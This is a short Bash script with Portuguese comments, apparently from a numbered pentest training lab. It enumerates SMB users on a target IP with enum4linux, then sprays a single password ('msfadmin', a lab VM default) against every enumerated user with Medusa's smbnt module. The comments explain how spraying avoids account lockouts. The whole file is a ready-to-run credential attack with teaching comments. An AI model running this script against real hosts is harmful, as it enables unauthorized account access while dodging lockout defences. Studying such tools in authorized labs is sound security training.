#!/usr/bin/env bash
# ---------------------------------------------------------------
# 04 - Password spraying em SMB (+ enumeração de usuários)
#
# FORÇA BRUTA x PASSWORD SPRAYING:
#   - Força bruta: muitas senhas contra 1 usuário (barulhento, trava conta).
#   - Password spraying: 1 senha "fraca comum" contra MUITOS usuários.
#     Evita travar contas porque cada usuário leva só 1 tentativa.
#
# PASSO A: enumerar (descobrir) os usuários do alvo com enum4linux.
# PASSO B: testar UMA senha contra todos eles com Medusa no módulo smbnt.
#
# Uso:  ./04-spray-smb.sh 10.0.0.20
# ---------------------------------------------------------------
set -euo pipefail

ALVO="${1:-}"
[ -z "$ALVO" ] && { echo "Uso: $0 <IP-do-alvo>"; exit 1; }

echo "[*] PASSO A - Enumerando usuários em $ALVO com enum4linux ..."
enum4linux -U "$ALVO" | tee "enum4linux-$ALVO.txt"

echo
echo "[*] Edite o arquivo ../wordlists/usuarios.txt com os usuários que apareceram acima,"
echo "    depois rode o PASSO B abaixo."
echo

echo "[*] PASSO B - Password spraying (1 senha para todos os usuários) ..."
# -p  => UMA senha só (minúsculo). Para spraying, não use -P (lista).
medusa \
  -h "$ALVO" \
  -U ../wordlists/usuarios.txt \
  -p "msfadmin" \
  -M smbnt \
  -t 1 \
  -O "medusa-smb-$ALVO.log"

echo
echo "[*] Log salvo em medusa-smb-$ALVO.log"
